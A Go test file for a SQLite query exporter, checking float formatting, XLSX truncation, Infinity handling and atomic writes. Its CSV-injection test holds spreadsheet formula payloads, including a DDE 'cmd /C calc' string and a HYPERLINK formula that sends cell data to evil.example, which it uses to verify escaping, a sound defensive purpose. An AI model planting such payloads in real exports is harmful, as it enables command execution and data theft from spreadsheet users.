package exporter

import (
	"archive/zip"
	"context"
	"database/sql"
	"encoding/csv"
	"encoding/json"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/xuri/excelize/v2"
)

// readCSVRows 去掉 BOM 后解析导出的 CSV。
func readCSVRows(t *testing.T, path string) [][]string {
	t.Helper()
	data := readAll(t, path)
	if len(data) >= 3 && data[0] == 0xEF {
		data = data[3:]
	}
	rows, err := csv.NewReader(strings.NewReader(string(data))).ReadAll()
	if err != nil {
		t.Fatalf("解析导出的 CSV 失败: %v", err)
	}
	return rows
}

// 回归（P3-22）：CSV 里的浮点数用 %v 输出成科学计数法（1000000.0 → 1e+06、
// 123456789.125 → 1.23456789125e+08），可读性差，下游按文本处理的工具也容易出错。
func TestExportCSVFloatNotScientific(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err := db.Exec(`CREATE TABLE f (v REAL);
		INSERT INTO f VALUES (1000000.0), (123456789.125), (0.1), (1e21), (1.5e-7), (0.000001), (-2.5), (0.0), (9223372036854775807.0)`); err != nil {
		t.Fatalf("准备数据失败: %v", err)
	}
	path := filepath.Join(t.TempDir(), "float.csv")
	if _, err := Export(context.Background(), db, "SELECT v FROM f", FormatCSV, path); err != nil {
		t.Fatalf("导出失败: %v", err)
	}
	got := readCSVRows(t, path)
	want := []string{"1000000", "123456789.125", "0.1", "1e+21", "1.5e-07", "0.000001", "-2.5", "0", "9223372036854776000"}
	if len(got) != len(want)+1 {
		t.Fatalf("行数不符: %d %q", len(got), got)
	}
	for i, w := range want {
		if got[i+1][0] != w {
			t.Errorf("第 %d 行 = %q, want %q", i+1, got[i+1][0], w)
		}
	}
}

// 回归（P3-23）：CSV 导出原样写出以 = + - @ 开头的文本，用 Excel 打开会被当成公式
// 执行（CSV 注入）。默认给这类文本加前置单引号；纯数字（+86…、-12.5）不是公式，
// 原样写出；需要把文件交给其他程序原样消费时可以用 Options 关闭。
func TestExportCSVFormulaEscape(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	// 带一列序号：只有一列且取值为空时整行是空行，CSV 读取器会跳过
	if _, err := db.Exec(`CREATE TABLE inj (id INTEGER, v TEXT);
		INSERT INTO inj VALUES
			(1, '=1+1'),
			(2, '+cmd|'' /C calc''!A0'),
			(3, '-2+3+cmd|'' /C calc''!A0'),
			(4, '=HYPERLINK("http://evil.example/?"&A1,"x")'),
			(5, '@SUM(A1:A9)'),
			(6, char(9) || '=1'),
			(7, char(13) || '=1'),
			(8, 'hello'),
			(9, '+8613800000000'),
			(10, '-12.5'),
			(11, '='),
			(12, ''),
			(13, NULL)`); err != nil {
		t.Fatalf("准备数据失败: %v", err)
	}

	path := filepath.Join(t.TempDir(), "inj.csv")
	// 列别名故意用恶意列名：表头同样可能成为注入载体
	query := `SELECT id, v AS "=cmd|' /C calc'!A0" FROM inj ORDER BY id`
	if _, err := Export(context.Background(), db, query, FormatCSV, path); err != nil {
		t.Fatalf("导出失败: %v", err)
	}
	rows := readCSVRows(t, path)
	if len(rows) != 14 {
		t.Fatalf("行数不符: %d %q", len(rows), rows)
	}
	if rows[0][1] != `'=cmd|' /C calc'!A0` {
		t.Errorf("以 = 开头的列名也应转义: %q", rows[0][1])
	}
	want := []string{
		`'=1+1`,
		`'+cmd|' /C calc'!A0`,
		`'-2+3+cmd|' /C calc'!A0`,
		`'=HYPERLINK("http://evil.example/?"&A1,"x")`,
		`'@SUM(A1:A9)`,
		"'\t=1",
		"'\r=1",
		"hello",
		"+8613800000000",
		"-12.5",
		`'=`,
		"",
		"",
	}
	for i, w := range want {
		if rows[i+1][1] != w {
			t.Errorf("第 %d 行 = %q, want %q", i+1, rows[i+1][1], w)
		}
	}

	// 关闭转义：原样写出
	raw := filepath.Join(t.TempDir(), "raw.csv")
	if _, err := ExportWithOptions(context.Background(), db, "SELECT v FROM inj", FormatCSV, raw, Options{}); err != nil {
		t.Fatalf("导出失败: %v", err)
	}
	rows = readCSVRows(t, raw)
	if rows[1][0] != "=1+1" || rows[2][0] != "+cmd|' /C calc'!A0" || rows[5][0] != "@SUM(A1:A9)" {
		t.Errorf("关闭转义后应原样写出: %q", []string{rows[1][0], rows[2][0], rows[5][0]})
	}
	_ = want
}

// 回归（P3-24）：XLSX 单元格上限 32767 字符，超长文本被 excelize 静默截断；
// BLOB 的 Base64 超长时同样被截成一段看似合法的残缺 Base64。
func TestExportXLSXLongCell(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	const limit = 32767
	long := strings.Repeat("长", limit+7000)       // 多字节字符：必须按字符而不是按字节截
	emojiLong := strings.Repeat("😀", limit/2+100) // 代理对：Excel 按 UTF-16 单元计数
	if _, err := db.Exec(`CREATE TABLE big (id INTEGER PRIMARY KEY, note TEXT, data BLOB);
		INSERT INTO big VALUES (1, ?, x'0102'), (2, ?, NULL), (3, ?, NULL), (4, NULL, zeroblob(30000))`,
		strings.Repeat("a", limit), long, emojiLong); err != nil {
		t.Fatalf("准备数据失败: %v", err)
	}
	path := filepath.Join(t.TempDir(), "big.xlsx")
	res, err := Export(context.Background(), db, "SELECT id, note, data FROM big ORDER BY id", FormatXLSX, path)
	if err != nil {
		t.Fatalf("导出不应失败: %v", err)
	}
	// 第 1 行恰好 32767 字符不截断；超长文本、超出 UTF-16 单元预算的 emoji、超长 Base64 各截断一次
	if res.Truncated != 3 {
		t.Errorf("应报告 3 个被截断的单元格，实际 %d", res.Truncated)
	}

	f, err := excelize.OpenFile(path)
	if err != nil {
		t.Fatalf("回读 XLSX 失败: %v", err)
	}
	defer f.Close()
	cell := func(name string) string {
		v, _ := f.GetCellValue(f.GetSheetName(0), name)
		return v
	}
	if got := []rune(cell("B2")); len(got) != limit {
		t.Errorf("恰好 32767 字符的单元格不应被截断: %d", len(got))
	}
	if got := []rune(cell("B3")); len(got) != limit || string(got) != strings.Repeat("长", limit) {
		t.Errorf("超长文本应截到 32767 个字符: %d", len(got))
	}
	if got := cell("B4"); !strings.HasPrefix(got, "😀") || utf16Units(got) > limit {
		t.Errorf("超出 UTF-16 单元预算的单元格应截到上限内: %d", utf16Units(got))
	}
	blobCell := cell("C5")
	if !strings.Contains(blobCell, "30000") || strings.Contains(blobCell, "AAAA") {
		t.Errorf("超长 BLOB 应写成说明而不是残缺 Base64: %q", blobCell[:min(60, len(blobCell))])
	}
	if !contains(cell("C2"), "AQI=") {
		t.Errorf("短 BLOB 仍应是 Base64: %q", cell("C2"))
	}
}

// 回归（P3-25）：查询结果含 Inf 时 JSON 导出整体失败（json: unsupported value: +Inf），
// 而且失败后磁盘上留下半截文件、覆盖掉原有文件。
func TestExportJSONInfinityAndNoPartialFile(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err := db.Exec(`CREATE TABLE f (v REAL); INSERT INTO f VALUES (1.5), (9e999), (-9e999), (0.0)`); err != nil {
		t.Fatalf("准备数据失败: %v", err)
	}
	path := filepath.Join(t.TempDir(), "inf.json")
	if _, err := Export(context.Background(), db, "SELECT v FROM f", FormatJSON, path); err != nil {
		t.Fatalf("含 Inf 的结果应能导出 JSON: %v", err)
	}
	var rows []map[string]any
	if err := json.Unmarshal(readAll(t, path), &rows); err != nil {
		t.Fatalf("导出的 JSON 无法解析: %v", err)
	}
	if len(rows) != 4 || rows[0]["v"] != 1.5 || rows[1]["v"] != "Infinity" || rows[2]["v"] != "-Infinity" || rows[3]["v"] != 0.0 {
		t.Errorf("Inf 应导出为字符串 Infinity / -Infinity: %v", rows)
	}

	// 中途失败（第 500 行触发整数溢出）：不得留下半截文件，也不得破坏已有文件
	target := filepath.Join(t.TempDir(), "partial.out")
	if err := os.WriteFile(target, []byte("existing"), 0o644); err != nil {
		t.Fatal(err)
	}
	failing := `WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT CASE WHEN x = 500 THEN abs(-9223372036854775808) ELSE x + 1 END FROM c WHERE x < 1000) SELECT x FROM c`
	for _, format := range []string{FormatJSON, FormatCSV, FormatXLSX} {
		if _, err := Export(context.Background(), db, failing, format, target); err == nil {
			t.Fatalf("%s：中途出错的结果导出应报错", format)
		}
		if data, rerr := os.ReadFile(target); rerr != nil || string(data) != "existing" {
			t.Errorf("%s：失败的导出不应改动已有文件: %q %v", format, data, rerr)
		}
		leftovers, _ := filepath.Glob(target + "*")
		if len(leftovers) != 1 {
			t.Errorf("%s：失败的导出不应残留临时文件: %v", format, leftovers)
		}
	}
	// 目标不存在时，失败的导出同样不留文件
	fresh := filepath.Join(t.TempDir(), "fresh.csv")
	if _, err := Export(context.Background(), db, failing, FormatCSV, fresh); err == nil {
		t.Fatal("中途出错的结果导出应报错")
	}
	if _, serr := os.Stat(fresh); serr == nil {
		t.Errorf("失败的导出不应留下文件: %s", fresh)
	}
}

// 配套覆盖：成功的导出覆盖已有文件；BLOB 的 Base64 不做公式转义；XLSX 的文本单元格
// 不会被写成公式（所以不需要转义），含 Inf 时也不会写出损坏的文件。
func TestExportOverwriteAndFidelity(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	// x'FB0102' 的 Base64 是 "+wEC"：以 + 开头，转义会破坏 BLOB 内容
	if _, err := db.Exec(`CREATE TABLE b (id INTEGER PRIMARY KEY, data BLOB, v REAL, note TEXT);
		INSERT INTO b VALUES (1, x'FB0102', 1.0, '=1+1'), (2, x'DEADBEEF', 9e999, '+cmd|x')`); err != nil {
		t.Fatalf("准备数据失败: %v", err)
	}

	target := filepath.Join(t.TempDir(), "b.csv")
	if err := os.WriteFile(target, []byte("old content"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := Export(context.Background(), db, "SELECT id, data, note FROM b ORDER BY id", FormatCSV, target); err != nil {
		t.Fatalf("导出失败: %v", err)
	}
	rows := readCSVRows(t, target)
	if len(rows) != 3 || rows[1][1] != "+wEC" || rows[2][1] != "3q2+7w==" {
		t.Errorf("BLOB 的 Base64 不应被公式转义改动: %q", rows)
	}
	if rows[1][2] != "'=1+1" || rows[2][2] != "'+cmd|x" {
		t.Errorf("文本仍应转义: %q", rows)
	}
	leftovers, _ := filepath.Glob(filepath.Join(filepath.Dir(target), "*"))
	if len(leftovers) != 1 {
		t.Errorf("成功的导出不应残留临时文件: %v", leftovers)
	}

	xlsx := filepath.Join(t.TempDir(), "b.xlsx")
	if _, err := Export(context.Background(), db, "SELECT * FROM b ORDER BY id", FormatXLSX, xlsx); err != nil {
		t.Fatalf("导出 XLSX 失败: %v", err)
	}
	f, err := excelize.OpenFile(xlsx)
	if err != nil {
		t.Fatalf("回读 XLSX 失败: %v", err)
	}
	defer f.Close()
	sheet := f.GetSheetName(0)
	if v, _ := f.GetCellValue(sheet, "D2"); v != "=1+1" {
		t.Errorf("XLSX 文本应原样写出: %q", v)
	}
	if ct, _ := f.GetCellType(sheet, "D2"); ct != excelize.CellTypeInlineString {
		t.Errorf("以 = 开头的文本在 XLSX 里应是字符串单元格，不是公式: %v", ct)
	}
	if v, _ := f.GetCellValue(sheet, "C3"); v != "Infinity" {
		t.Errorf("XLSX 里的 Inf 应写成文本: %q", v)
	}
	zr, err := zip.OpenReader(xlsx)
	if err != nil {
		t.Fatalf("打开 XLSX 失败: %v", err)
	}
	defer zr.Close()
	for _, zf := range zr.File {
		if !strings.HasPrefix(zf.Name, "xl/worksheets/") || !strings.HasSuffix(zf.Name, ".xml") {
			continue
		}
		rc, err := zf.Open()
		if err != nil {
			t.Fatalf("读取工作表失败: %v", err)
		}
		xmlData, _ := io.ReadAll(rc)
		rc.Close()
		if strings.Contains(string(xmlData), "<f>") {
			t.Errorf("%s 不应包含公式: %s", zf.Name, xmlData)
		}
	}
}
